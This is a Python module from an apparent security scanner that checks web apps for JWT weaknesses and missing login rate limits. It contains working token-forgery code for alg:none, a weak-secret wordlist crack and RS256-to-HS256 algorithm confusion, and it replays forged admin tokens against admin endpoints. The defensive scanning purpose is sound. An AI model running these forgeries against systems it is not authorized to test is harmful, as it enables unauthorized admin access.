"""JWT structural checks, privilege-escalation proof, and auth-endpoint
rate-limit probing.

This scanner never attempts credential brute force against real accounts —
every check here either reuses a JWT the app already issued (e.g. from a
login response/cookie) or forges a new one from a weakness that token
itself already demonstrates (alg:none accepted, or a crackable weak
secret).

When a JWT weakness is confirmed, this doesn't stop at "the signature can
be forged" as a structural fact: it forges a token carrying elevated
claims (role:admin and the handful of other common shapes apps use) and
sends it, unauthenticated, at a short list of admin/management endpoints
(the same list bfla.py uses). If an endpoint denies an anonymous request
but grants the forged one, that's concrete, observed proof that the
weakness translates into real elevated access — not just a theoretical
possibility.
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
from urllib.parse import urljoin, urlparse

import httpx
import jwt
from cryptography.hazmat.primitives import serialization
from jwt.algorithms import RSAAlgorithm

from cyberlens.core.admin_candidates import looks_like_real_access, select_admin_candidates
from cyberlens.core.cvss import severity_from_score
from cyberlens.core.models import Finding, PassedControl
from cyberlens.core.patterns import mask
from cyberlens.scanners.base import BaseScanner, ScanContext, ScannerOutput

_WEAK_SECRETS = ("secret", "password", "123456", "changeme", "", "jwt_secret")
_AUTH_PATH_CANDIDATES = ("/api/v1/auth/login", "/auth/login", "/login", "/api/login")
_JWKS_PATH_CANDIDATES = ("/.well-known/jwks.json", "/jwks.json")
# RS*: the common asymmetric case in the wild (RSA). ES*/PS* alg-confusion exists too, but
# the exploitable JWK->raw-secret conversion below is RSA-specific; scoped narrowly on purpose
# rather than guessing at EC/PSS key material.
_ASYMMETRIC_ALGS = frozenset({"rs256", "rs384", "rs512"})


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _forge_hs256_token(claims: dict, secret: bytes) -> str:
    """Builds an HS256 JWS by hand, HMAC-signed with `secret` (here, the target's own
    RSA public key, PEM-encoded) — the classic RS256-to-HS256 algorithm-confusion
    forgery. Deliberately bypasses jwt.encode(): PyJWT's own HMACAlgorithm.prepare_key
    refuses a key that looks like a PEM public key specifically to block this misuse,
    which is exactly the forgery this scanner needs to attempt against the *target*."""
    header_b64 = _b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    payload_b64 = _b64url(json.dumps(claims, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()
    signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{_b64url(signature)}"
_BURST_REQUESTS = 15
_TIMEOUT_SECONDS = 10.0
_MAX_ESCALATION_CANDIDATES = 21
_ADMIN_CLAIM_OVERRIDES = {
    "role": "admin",
    "roles": ["admin"],
    "isAdmin": True,
    "is_admin": True,
    "admin": True,
    "scope": "admin",
    "permissions": ["admin"],
}


class JWTAuthScanner(BaseScanner):
    name = "jwt_auth"

    async def run(self, ctx: ScanContext) -> ScannerOutput:
        output = ScannerOutput()

        token, source = await self._find_sample_jwt(ctx)
        if token:
            await self._check_jwt_weaknesses(ctx, token, source, output)

        auth_path = self._pick_auth_path(ctx)
        if auth_path:
            await self._check_rate_limiting(ctx, auth_path, output)

        return output

    async def _find_sample_jwt(
        self, ctx: ScanContext
    ) -> tuple[str | None, tuple[str, str | None]]:
        """Look for a JWT already present on the target (e.g. set as a cookie), and
        where it came from — needed later to replay a forged token the same way
        (as that same cookie, or as a Bearer header)."""
        try:
            response = await ctx.client.get(ctx.target)
        except httpx.HTTPError:
            return None, ("header", None)

        for cookie_name, cookie_value in response.cookies.items():
            if cookie_value.count(".") == 2:
                return cookie_value, ("cookie", cookie_name)

        auth_header = response.headers.get("authorization", "")
        if auth_header.lower().startswith("bearer "):
            return auth_header.split(" ", 1)[1], ("header", None)

        return None, ("header", None)

    async def _check_jwt_weaknesses(
        self, ctx: ScanContext, token: str, source: tuple[str, str | None], output: ScannerOutput
    ) -> None:
        try:
            header = jwt.get_unverified_header(token)
            claims = jwt.decode(token, options={"verify_signature": False})
        except jwt.PyJWTError:
            return

        alg = header.get("alg", "").lower()

        if alg == "none":
            output.findings.append(
                Finding(
                    id="jwt-alg-none-accepted",
                    title="JWT 'alg: none' Not Rejected",
                    severity=severity_from_score(9.1),
                    cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                    cvss_score=9.1,
                    cwe="CWE-347",
                    description="The observed JWT uses alg:none, meaning tokens are unsigned.",
                    evidence=f"JWT header: {header}",
                    impact="An attacker can forge arbitrary tokens (including elevated "
                    "privileges) with no signature at all.",
                    remediation="Reject alg:none explicitly and pin an allow-list of accepted "
                    "signing algorithms server-side.",
                    affected_endpoint=ctx.target,
                )
            )
            await self._prove_privilege_escalation(ctx, output, claims, source, "none", "")
            return

        if alg.startswith("hs"):
            cracked_secret = None
            for candidate in _WEAK_SECRETS:
                try:
                    jwt.decode(token, candidate, algorithms=[header.get("alg", "HS256")])
                    cracked_secret = candidate
                    break
                except jwt.PyJWTError:
                    continue

            if cracked_secret is not None:
                output.findings.append(
                    Finding(
                        id="jwt-weak-secret",
                        title="JWT Signed With a Weak/Guessable Secret",
                        severity=severity_from_score(9.1),
                        cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                        cvss_score=9.1,
                        cwe="CWE-321",
                        description="The JWT signature validates against a common weak secret.",
                        evidence=f"Signature verified using guessed secret: "
                        f"{cracked_secret or '<empty string>'!r}",
                        impact="An attacker can forge valid, signed tokens for any user/role.",
                        remediation="Use a long, randomly generated signing secret (or move to "
                        "asymmetric signing) stored outside source control.",
                        affected_endpoint=ctx.target,
                    )
                )
                await self._prove_privilege_escalation(
                    ctx, output, claims, source, header.get("alg", "HS256"), cracked_secret
                )
            else:
                output.passed_controls.append(
                    PassedControl(
                        label="JWT signing",
                        detail="alg:none is rejected and the signing secret resists a common "
                        "weak-secret wordlist.",
                        scanner=self.name,
                    )
                )
            return

        if alg in _ASYMMETRIC_ALGS:
            pem_secret = await self._find_alg_confusion_key(ctx, header)
            if pem_secret is not None:
                output.findings.append(self._alg_confusion_finding(ctx, alg))
                forged_claims = {**claims, **_ADMIN_CLAIM_OVERRIDES}
                forged_token = _forge_hs256_token(forged_claims, pem_secret)
                await self._probe_admin_candidates_with_forged_token(
                    ctx, output, source, forged_token, "HS256"
                )
            else:
                output.passed_controls.append(
                    PassedControl(
                        label="JWT signing",
                        detail=f"{alg.upper()} is used; no exploitable published public key "
                        "was found for an RS256-to-HS256 algorithm-confusion attempt.",
                        scanner=self.name,
                    )
                )
            return

        output.passed_controls.append(
            PassedControl(
                label="JWT signing",
                detail=f"alg:{alg} is not one of the signing weaknesses this scanner checks for.",
                scanner=self.name,
            )
        )

    async def _find_alg_confusion_key(self, ctx: ScanContext, header: dict) -> bytes | None:
        """Looks up the target's own published JWKS for the RSA public key matching this
        token's `kid` (or the sole key, if there's exactly one and no `kid` to disambiguate),
        and returns it PEM-encoded — the exact bytes an attacker would feed to an HS256 HMAC
        as the "secret" in a classic RS256-to-HS256 algorithm-confusion forgery. None if no
        JWKS is reachable, or the right key can't be identified unambiguously."""
        keys: list[dict] = []
        for path in _JWKS_PATH_CANDIDATES:
            try:
                response = await ctx.client.get(urljoin(ctx.target, path))
            except httpx.HTTPError:
                continue
            if response.status_code != 200:
                continue
            try:
                candidate_keys = response.json().get("keys")
            except ValueError:
                continue
            if isinstance(candidate_keys, list) and candidate_keys:
                keys = candidate_keys
                break

        if not keys:
            return None

        kid = header.get("kid")
        if kid is not None:
            jwk = next((k for k in keys if k.get("kid") == kid), None)
        elif len(keys) == 1:
            jwk = keys[0]
        else:
            jwk = None  # several keys, no kid to disambiguate - don't guess which applies
        if jwk is None:
            return None

        try:
            public_key = RSAAlgorithm.from_jwk(json.dumps(jwk))
        except (jwt.PyJWTError, ValueError, KeyError, TypeError):
            return None
        return public_key.public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )

    def _alg_confusion_finding(self, ctx: ScanContext, alg: str) -> Finding:
        score = 8.1
        return Finding(
            id="jwt-rs256-alg-confusion-key-exposed",
            title="RSA Public Key Exposed Enables RS256-to-HS256 Algorithm Confusion",
            severity=severity_from_score(score),
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
            cvss_score=score,
            cwe="CWE-347",
            description=f"The JWT uses {alg.upper()} (asymmetric) signing, and the matching "
            "RSA public key is published at a reachable JWKS endpoint. If the server's JWT "
            "verification accepts more than one algorithm for the same key parameter (a "
            "common library misconfiguration), that same public key can be used as an "
            "HMAC-SHA256 secret to sign a forged, validly-verifying token.",
            evidence=f"JWT alg: {alg.upper()}; a matching RSA public key was found in the "
            "target's published JWKS.",
            impact="If the server's verification call is exploitable this way, an attacker "
            "who has only ever seen the (intentionally public) key can forge arbitrary, "
            "validly-signed tokens, including elevated-privilege claims.",
            remediation="Pin the exact expected algorithm when verifying a token (never "
            "accept a list mixing symmetric and asymmetric algorithms for the same key "
            "parameter), using a verification call that requires the algorithm explicitly "
            "rather than trusting the one named in the token's own header.",
            affected_endpoint=ctx.target,
        )

    async def _prove_privilege_escalation(
        self,
        ctx: ScanContext,
        output: ScannerOutput,
        claims: dict,
        source: tuple[str, str | None],
        forge_alg: str,
        forge_key: str | bytes,
    ) -> None:
        """Forge a token carrying elevated claims from the weakness just confirmed,
        and check whether it actually grants access an anonymous request doesn't —
        real, observed proof of privilege escalation, not just "the signature can be
        forged" as a theoretical fact."""
        forged_claims = {**claims, **_ADMIN_CLAIM_OVERRIDES}
        try:
            forged_token = jwt.encode(forged_claims, key=forge_key, algorithm=forge_alg)
        except (jwt.PyJWTError, NotImplementedError):
            return

        await self._probe_admin_candidates_with_forged_token(
            ctx, output, source, forged_token, forge_alg
        )

    async def _probe_admin_candidates_with_forged_token(
        self,
        ctx: ScanContext,
        output: ScannerOutput,
        source: tuple[str, str | None],
        forged_token: str,
        forge_alg: str,
    ) -> None:
        candidates = select_admin_candidates(ctx, _MAX_ESCALATION_CANDIDATES)
        if not candidates:
            return

        kind, cookie_name = source
        async with httpx.AsyncClient(timeout=_TIMEOUT_SECONDS, follow_redirects=True) as client:
            for url in candidates:
                anon_response = await self._safe_get(client, url)
                if anon_response is None or looks_like_real_access(anon_response):
                    continue  # already accessible anonymously: no escalation to prove here

                if kind == "cookie":
                    forged_headers = {"Cookie": f"{cookie_name}={forged_token}"}
                else:
                    forged_headers = {"Authorization": f"Bearer {forged_token}"}
                forged_response = await self._safe_get(client, url, headers=forged_headers)

                if forged_response is not None and looks_like_real_access(forged_response):
                    output.findings.append(
                        self._escalation_finding(url, forged_token, forge_alg, forged_headers)
                    )
                    return  # one concrete, reproducible proof is enough

    async def _safe_get(self, client: httpx.AsyncClient, url: str, **kwargs) -> httpx.Response | None:
        try:
            return await client.get(url, **kwargs)
        except httpx.HTTPError:
            return None

    async def verify(self, ctx: ScanContext, finding: Finding) -> None:
        """Re-does the same anonymous-vs-forged-token comparison on a fresh request:
        the forged token is already computed and stored (forging is deterministic, not
        something that could have been a one-off fluke), so this re-checks that the
        *endpoint's own behavior* (deny anonymous, grant the forged token) still holds."""
        info = finding.verify_context
        if not info or "url" not in info:
            return

        async with httpx.AsyncClient(timeout=_TIMEOUT_SECONDS, follow_redirects=True) as client:
            try:
                anon_response = await client.get(info["url"])
                forged_response = await client.get(info["url"], headers=info["forged_headers"])
            except httpx.HTTPError as exc:
                finding.verification_status = "error"
                finding.verification_note = f"Re-probe request failed: {exc!r}"
                return

        if not looks_like_real_access(anon_response) and looks_like_real_access(forged_response):
            finding.verification_status = "reproduced"
            finding.verification_note = (
                "The anonymous-denied/forged-granted pattern reproduced on an independent re-probe."
            )
        else:
            finding.verification_status = "not_reproduced"
            finding.verification_note = (
                "The anonymous-denied/forged-granted pattern did NOT reproduce on a second, "
                "independent probe — the endpoint's access control may have changed, or this "
                "was a transient result. Still shown below for manual review, not dropped "
                "automatically."
            )

    def _escalation_finding(
        self, url: str, forged_token: str, forge_alg: str, forged_headers: dict
    ) -> Finding:
        score = 9.8
        return Finding(
            id=f"jwt-privilege-escalation-proven-{urlparse(url).path.strip('/').replace('/', '-') or 'root'}",
            verify_context={"url": url, "forged_headers": forged_headers},
            title="JWT Forgery Grants Real Admin Access (Confirmed)",
            severity=severity_from_score(score),
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
            cvss_score=score,
            cwe="CWE-863",
            description=f"A token forged from the JWT signing weakness above, carrying "
            f"admin-level claims, was granted access to {url} — a request with no token "
            "at all was not. This isn't just a forgeable signature: it's a confirmed, "
            "reproducible path to unauthorized admin access.",
            evidence=f"GET {url} without a token -> denied/gated. GET {url} with a "
            f"forged ({forge_alg}) token carrying admin-level claims -> granted. "
            f"Forged token: {mask(forged_token)}",
            impact="An attacker who observes this app's own JWT (e.g. by creating a free "
            "account) can forge their own admin session and fully compromise the "
            "application, with no credentials beyond what the weak signing scheme hands "
            "them for free.",
            remediation="Fix the signing weakness above first (reject alg:none, use a strong "
            "secret or asymmetric signing); additionally, never trust privilege claims from "
            "a JWT without validating them against the server's own authoritative source of "
            "truth for that user's role.",
            affected_endpoint=url,
        )

    def _pick_auth_path(self, ctx: ScanContext) -> str | None:
        for candidate in _AUTH_PATH_CANDIDATES:
            if candidate in ctx.discovered_endpoints:
                return candidate
        return _AUTH_PATH_CANDIDATES[0]

    async def _check_rate_limiting(self, ctx: ScanContext, path: str, output: ScannerOutput) -> None:
        url = urljoin(ctx.target, path)
        try:
            responses = await asyncio.gather(
                *[
                    ctx.client.post(url, json={"email": "probe@cyberlens.invalid", "password": "wrong"})
                    for _ in range(_BURST_REQUESTS)
                ],
                return_exceptions=True,
            )
        except Exception:
            return

        statuses = [r.status_code for r in responses if isinstance(r, httpx.Response)]
        if not statuses:
            return

        if 429 in statuses:
            output.passed_controls.append(
                PassedControl(
                    label="Rate limiting",
                    detail=f"{path} returned HTTP 429 after a burst of {_BURST_REQUESTS} requests.",
                    scanner=self.name,
                )
            )
        else:
            output.findings.append(
                Finding(
                    id="jwt-auth-no-rate-limiting",
                    title="No Rate Limiting on Authentication Endpoint",
                    severity=severity_from_score(6.5),
                    cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L",
                    cvss_score=6.5,
                    cwe="CWE-307",
                    description=f"{path} accepted {_BURST_REQUESTS} consecutive requests without "
                    "any HTTP 429/backoff response.",
                    evidence=f"POST {url} x{_BURST_REQUESTS} -> statuses observed: {sorted(set(statuses))}",
                    impact="Enables credential brute forcing and account enumeration at scale.",
                    remediation="Add per-IP/per-account rate limiting (e.g. token bucket) on "
                    "authentication endpoints, returning 429 with Retry-After once exceeded.",
                    affected_endpoint=url,
                )
            )
